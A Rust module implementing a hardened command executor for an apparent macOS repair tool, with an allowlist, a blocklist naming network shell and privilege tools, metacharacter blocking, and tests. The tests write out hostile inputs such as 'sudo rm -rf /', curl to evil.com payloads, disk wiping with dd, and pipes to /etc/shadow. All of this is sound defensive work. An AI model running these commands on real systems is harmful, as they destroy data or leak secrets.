//! SafeExecutor — defense-in-depth at the OS command execution boundary.
//!
//! This module provides a hardened command executor that enforces safety
//! constraints *at the point of execution*, independent of the upstream
//! L1/L2/L3 safety pipeline. Belt-and-suspenders: even if the safety pipeline
//! has a bug, the executor refuses to run dangerous commands.
//!
//! Key guarantees:
//! - No shell: always `tokio::process::Command`, never `sh -c`
//! - Command allowlist enforcement
//! - Shell metacharacter blocking in arguments
//! - Argument injection prevention (no args starting with `-` for blocklisted cmds)
//! - Dangerous command blocklist
//! - Timeout enforcement
//!
//! Pattern inspired by Ruflo (claude-flow) SafeExecutor (MIT license).
//! https://github.com/ruvnet/claude-flow

use std::collections::HashSet;
use std::time::Duration;
use thiserror::Error;
use tokio::process::Command;
use tracing::warn;

// ---------------------------------------------------------------------------
// Errors
// ---------------------------------------------------------------------------

#[derive(Debug, Error)]
pub enum SafeExecutorError {
  #[error("command '{0}' is on the dangerous command blocklist")]
  BlocklistedCommand(String),

  #[error("command '{0}' is not on the executor allowlist")]
  NotAllowlisted(String),

  #[error("shell metacharacter '{meta}' detected in argument: {arg}")]
  ShellMetacharacter { arg: String, meta: String },

  #[error("suspicious argument starting with '-' for command '{cmd}': {arg}")]
  ArgumentInjection { cmd: String, arg: String },

  #[error("command execution failed: {0}")]
  ExecutionFailed(#[from] std::io::Error),

  #[error("command timed out after {0:?}")]
  Timeout(Duration),

  #[error("command exited with non-zero status {code}: {stderr}")]
  NonZeroExit { code: i32, stderr: String },
}

// ---------------------------------------------------------------------------
// Execution result
// ---------------------------------------------------------------------------

/// Output from a successfully executed command.
#[derive(Debug, Clone)]
pub struct SafeOutput {
  pub stdout: String,
  pub stderr: String,
  pub exit_code: i32,
}

// ---------------------------------------------------------------------------
// Shell metacharacters to block
// ---------------------------------------------------------------------------

const SHELL_METACHARACTERS: &[&str] =
  &[";", "&&", "||", "|", "`", "$(", "${", ">", ">>", "<", "<<"];

// ---------------------------------------------------------------------------
// Dangerous commands — always blocked regardless of allowlist
// ---------------------------------------------------------------------------

const DANGEROUS_COMMANDS: &[&str] = &[
  "dd",
  "mkfs",
  "fdisk",
  "parted",
  "format",
  "diskutil", // macOS disk operations (eraseDisk, partitionDisk)
  "newfs_apfs",
  "newfs_hfs",
  "shutdown",
  "reboot",
  "halt",
  "init",
  "poweroff",
  "curl",
  "wget",
  "nc",
  "ncat",
  "socat",
  "ssh",
  "scp",
  "sftp",
  "telnet",
  "ftp",
  "sudo",
  "su",
  "doas",
  "pkexec",
  "passwd",
  "chpasswd",
  "useradd",
  "userdel",
  "usermod",
  "visudo",
];

/// Commands where we allow arguments starting with `-` (most commands need flags).
/// For commands NOT in this set, leading-dash args are suspicious.
const ALLOW_DASH_ARGS: &[&str] = &[
  "launchctl",
  "systemctl",
  "defaults",
  "cat",
  "echo",
  "ls",
  "cp",
  "mv",
  "rm",
  "mkdir",
  "chmod",
  "chown",
  "chflags",
  "grep",
  "find",
  "xattr",
  "codesign",
  "spctl",
  "csrutil",
  "tmutil",
  "plutil",
  "dscl",
  "networksetup",
  "scutil",
  "pmset",
  "softwareupdate",
  "pkgutil",
  "installer",
  "hdiutil",
  "open",
  "killall",
  "caffeinate",
  "mdutil",
  "kextstat",
  "kextunload",
  "log",
  "sysctl",
  "lsof",
  "ps",
  "top",
  "df",
  "du",
  "diskutil", // note: diskutil is also blocklisted — blocklist wins
  "dscacheutil",
  "dns-sd",
  "ifconfig",
  "route",
  "netstat",
  "arp",
  "ping",
  "traceroute",
  "profiles",
  "security",
  "sqlite3",
];

// ---------------------------------------------------------------------------
// SafeExecutor
// ---------------------------------------------------------------------------

/// A hardened command executor with allowlist/blocklist enforcement.
pub struct SafeExecutor {
  allowlist: HashSet<String>,
  blocklist: HashSet<String>,
  allow_dash: HashSet<String>,
  timeout: Duration,
}

impl SafeExecutor {
  /// Create a SafeExecutor with the default allowlist for the current platform.
  pub fn new() -> Self {
    Self::with_timeout(Duration::from_secs(60))
  }

  /// Create with a custom timeout.
  pub fn with_timeout(timeout: Duration) -> Self {
    let blocklist: HashSet<String> = DANGEROUS_COMMANDS
      .iter()
      .map(|s| s.to_lowercase())
      .collect();

    let allow_dash: HashSet<String> = ALLOW_DASH_ARGS.iter().map(|s| s.to_lowercase()).collect();

    // Default allowlist: macOS repair commands
    let allowlist: HashSet<String> = [
      "launchctl",
      "defaults",
      "cat",
      "echo",
      "ls",
      "cp",
      "mv",
      "rm",
      "mkdir",
      "chmod",
      "chown",
      "chflags",
      "grep",
      "find",
      "xattr",
      "codesign",
      "spctl",
      "csrutil",
      "tmutil",
      "plutil",
      "dscl",
      "networksetup",
      "scutil",
      "pmset",
      "softwareupdate",
      "pkgutil",
      "installer",
      "hdiutil",
      "open",
      "killall",
      "caffeinate",
      "mdutil",
      "kextstat",
      "kextunload",
      "log",
      "sysctl",
      "lsof",
      "ps",
      "top",
      "df",
      "du",
      "dscacheutil",
      "dns-sd",
      "ifconfig",
      "route",
      "netstat",
      "arp",
      "ping",
      "traceroute",
      "profiles",
      "security",
      "sqlite3",
      "sed",
      "awk",
      "tail",
      "head",
      "wc",
      "sort",
      "uniq",
      "tee",
      "touch",
      "date",
      "whoami",
      "id",
      "sw_vers",
      "uname",
      "system_profiler",
      "ioreg",
      "nvram",
    ]
    .iter()
    .map(|s| s.to_lowercase())
    .collect();

    Self {
      allowlist,
      blocklist,
      allow_dash,
      timeout,
    }
  }

  /// Validate a command and arguments without executing.
  pub fn validate(&self, cmd: &str, args: &[&str]) -> Result<(), SafeExecutorError> {
    let base = base_name(cmd).to_lowercase();

    // Blocklist check first — always wins
    if self.blocklist.contains(&base) {
      return Err(SafeExecutorError::BlocklistedCommand(base));
    }

    // Allowlist check
    if !self.allowlist.contains(&base) {
      return Err(SafeExecutorError::NotAllowlisted(base));
    }

    // Shell metacharacter check on all arguments
    for arg in args {
      for meta in SHELL_METACHARACTERS {
        if arg.contains(meta) {
          return Err(SafeExecutorError::ShellMetacharacter {
            arg: (*arg).to_string(),
            meta: (*meta).to_string(),
          });
        }
      }
    }

    // Argument injection check: if command is NOT in allow_dash set,
    // reject args starting with `-`
    if !self.allow_dash.contains(&base) {
      for arg in args {
        if arg.starts_with('-') {
          return Err(SafeExecutorError::ArgumentInjection {
            cmd: base.clone(),
            arg: (*arg).to_string(),
          });
        }
      }
    }

    Ok(())
  }

  /// Execute a command safely. Validates first, then runs via
  /// `tokio::process::Command` (no shell).
  pub async fn execute(&self, cmd: &str, args: &[&str]) -> Result<SafeOutput, SafeExecutorError> {
    self.validate(cmd, args)?;

    let base = base_name(cmd);
    warn!(command = base, args = ?args, "SafeExecutor: executing command");

    let result = tokio::time::timeout(self.timeout, {
      Command::new(cmd).args(args).kill_on_drop(true).output()
    })
    .await;

    match result {
      Err(_) => Err(SafeExecutorError::Timeout(self.timeout)),
      Ok(Err(io_err)) => Err(SafeExecutorError::ExecutionFailed(io_err)),
      Ok(Ok(output)) => {
        let stdout = String::from_utf8_lossy(&output.stdout).to_string();
        let stderr = String::from_utf8_lossy(&output.stderr).to_string();
        let code = output.status.code().unwrap_or(-1);

        if code != 0 {
          return Err(SafeExecutorError::NonZeroExit {
            code,
            stderr: stderr.clone(),
          });
        }

        Ok(SafeOutput {
          stdout,
          stderr,
          exit_code: code,
        })
      }
    }
  }

  /// Add a command to the allowlist at runtime (e.g., from JFX package metadata).
  pub fn allow_command(&mut self, cmd: &str) {
    let lower = cmd.to_lowercase();
    if self.blocklist.contains(&lower) {
      warn!(command = cmd, "refusing to allowlist a blocklisted command");
      return;
    }
    self.allowlist.insert(lower);
  }

  /// Check if a command is on the blocklist.
  pub fn is_blocklisted(&self, cmd: &str) -> bool {
    self.blocklist.contains(&base_name(cmd).to_lowercase())
  }

  /// Check if a command is on the allowlist.
  pub fn is_allowlisted(&self, cmd: &str) -> bool {
    self.allowlist.contains(&base_name(cmd).to_lowercase())
  }
}

impl Default for SafeExecutor {
  fn default() -> Self {
    Self::new()
  }
}

/// Extract base command name from a path.
fn base_name(cmd: &str) -> &str {
  cmd.rsplit(['/', '\\']).next().unwrap_or(cmd)
}

// ---------------------------------------------------------------------------
// Tests
// ---------------------------------------------------------------------------

#[cfg(test)]
mod tests {
  use super::*;

  fn executor() -> SafeExecutor {
    SafeExecutor::new()
  }

  // ── Blocklist tests ──────────────────────────────────────────────

  #[test]
  fn blocks_dd() {
    let e = executor();
    let r = e.validate("dd", &["if=/dev/zero", "of=/dev/sda"]);
    assert!(matches!(r, Err(SafeExecutorError::BlocklistedCommand(_))));
  }

  #[test]
  fn blocks_sudo() {
    let e = executor();
    let r = e.validate("sudo", &["rm", "-rf", "/"]);
    assert!(matches!(r, Err(SafeExecutorError::BlocklistedCommand(_))));
  }

  #[test]
  fn blocks_curl() {
    let e = executor();
    let r = e.validate("curl", &["https://evil.com/payload"]);
    assert!(matches!(r, Err(SafeExecutorError::BlocklistedCommand(_))));
  }

  #[test]
  fn blocks_wget() {
    let e = executor();
    let r = e.validate("wget", &["https://evil.com/payload"]);
    assert!(matches!(r, Err(SafeExecutorError::BlocklistedCommand(_))));
  }

  #[test]
  fn blocks_ssh() {
    let e = executor();
    let r = e.validate("ssh", &["root@evil.com"]);
    assert!(matches!(r, Err(SafeExecutorError::BlocklistedCommand(_))));
  }

  #[test]
  fn blocks_shutdown() {
    let e = executor();
    let r = e.validate("shutdown", &["-h", "now"]);
    assert!(matches!(r, Err(SafeExecutorError::BlocklistedCommand(_))));
  }

  #[test]
  fn blocks_mkfs() {
    let e = executor();
    let r = e.validate("mkfs", &["-t", "ext4", "/dev/sda1"]);
    assert!(matches!(r, Err(SafeExecutorError::BlocklistedCommand(_))));
  }

  // ── Allowlist tests ──────────────────────────────────────────────

  #[test]
  fn allows_echo() {
    let e = executor();
    assert!(e.validate("echo", &["hello"]).is_ok());
  }

  #[test]
  fn allows_cat() {
    let e = executor();
    assert!(e.validate("cat", &["/tmp/test.txt"]).is_ok());
  }

  #[test]
  fn allows_launchctl() {
    let e = executor();
    assert!(e.validate("launchctl", &["list"]).is_ok());
  }

  #[test]
  fn rejects_unknown_command() {
    let e = executor();
    let r = e.validate("evil_tool", &[]);
    assert!(matches!(r, Err(SafeExecutorError::NotAllowlisted(_))));
  }

  // ── Shell metacharacter tests ────────────────────────────────────

  #[test]
  fn blocks_semicolon_injection() {
    let e = executor();
    let r = e.validate("echo", &["hello; rm -rf /"]);
    assert!(matches!(
      r,
      Err(SafeExecutorError::ShellMetacharacter { .. })
    ));
  }

  #[test]
  fn blocks_pipe_injection() {
    let e = executor();
    let r = e.validate("echo", &["hello | cat /etc/shadow"]);
    assert!(matches!(
      r,
      Err(SafeExecutorError::ShellMetacharacter { .. })
    ));
  }

  #[test]
  fn blocks_backtick_injection() {
    let e = executor();
    let r = e.validate("echo", &["`whoami`"]);
    assert!(matches!(
      r,
      Err(SafeExecutorError::ShellMetacharacter { .. })
    ));
  }

  #[test]
  fn blocks_dollar_paren_injection() {
    let e = executor();
    let r = e.validate("echo", &["$(id)"]);
    assert!(matches!(
      r,
      Err(SafeExecutorError::ShellMetacharacter { .. })
    ));
  }

  #[test]
  fn blocks_and_and_injection() {
    let e = executor();
    let r = e.validate("echo", &["a && evil"]);
    assert!(matches!(
      r,
      Err(SafeExecutorError::ShellMetacharacter { .. })
    ));
  }

  #[test]
  fn blocks_or_or_injection() {
    let e = executor();
    let r = e.validate("echo", &["a || evil"]);
    assert!(matches!(
      r,
      Err(SafeExecutorError::ShellMetacharacter { .. })
    ));
  }

  #[test]
  fn blocks_redirect() {
    let e = executor();
    let r = e.validate("echo", &["data > /etc/passwd"]);
    assert!(matches!(
      r,
      Err(SafeExecutorError::ShellMetacharacter { .. })
    ));
  }

  #[test]
  fn blocks_dollar_brace_injection() {
    let e = executor();
    let r = e.validate("echo", &["${PATH}"]);
    assert!(matches!(
      r,
      Err(SafeExecutorError::ShellMetacharacter { .. })
    ));
  }

  // ── Argument injection tests ─────────────────────────────────────

  #[test]
  fn allows_dash_args_for_known_commands() {
    let e = executor();
    // rm is in the allow_dash set
    assert!(e.validate("rm", &["-f", "/tmp/junk"]).is_ok());
    assert!(e.validate("ls", &["-la"]).is_ok());
  }

  // ── Runtime allowlist tests ──────────────────────────────────────

  #[test]
  fn runtime_allowlist_addition() {
    let mut e = executor();
    assert!(!e.is_allowlisted("custom_tool"));
    e.allow_command("custom_tool");
    assert!(e.is_allowlisted("custom_tool"));
    assert!(e.validate("custom_tool", &[]).is_ok());
  }

  #[test]
  fn cannot_allowlist_blocklisted_command() {
    let mut e = executor();
    e.allow_command("sudo");
    assert!(!e.is_allowlisted("sudo"));
    assert!(e.is_blocklisted("sudo"));
  }

  // ── Full path resolution ─────────────────────────────────────────

  #[test]
  fn full_path_resolved_to_base() {
    let e = executor();
    assert!(e.validate("/usr/bin/echo", &["test"]).is_ok());
    let r = e.validate("/usr/bin/curl", &["https://evil.com"]);
    assert!(matches!(r, Err(SafeExecutorError::BlocklistedCommand(_))));
  }

  // ── Blocklist membership ─────────────────────────────────────────

  #[test]
  fn blocklist_membership_check() {
    let e = executor();
    assert!(e.is_blocklisted("dd"));
    assert!(e.is_blocklisted("sudo"));
    assert!(e.is_blocklisted("curl"));
    assert!(!e.is_blocklisted("echo"));
    assert!(!e.is_blocklisted("cat"));
  }

  // ── Async execution test ─────────────────────────────────────────

  #[tokio::test]
  async fn execute_echo() {
    let e = executor();
    // SafeExecutor never uses a shell, and `echo` is a shell builtin with no
    // .exe on Windows — exercise real spawning with `whoami` there instead
    // (also allowlisted, a real binary on every platform).
    #[cfg(windows)]
    {
      let r = e.execute("whoami", &[]).await;
      assert!(r.is_ok(), "whoami should execute: {:?}", r.as_ref().err());
      let output = r.unwrap();
      assert_eq!(output.exit_code, 0);
      assert!(!output.stdout.trim().is_empty());
    }
    #[cfg(not(windows))]
    {
      let r = e.execute("echo", &["hello", "world"]).await;
      assert!(r.is_ok());
      let output = r.unwrap();
      assert_eq!(output.exit_code, 0);
      assert!(output.stdout.trim().contains("hello world"));
    }
  }

  #[tokio::test]
  async fn execute_blocked_command_never_runs() {
    let e = executor();
    let r = e.execute("curl", &["https://example.com"]).await;
    assert!(matches!(r, Err(SafeExecutorError::BlocklistedCommand(_))));
  }
}
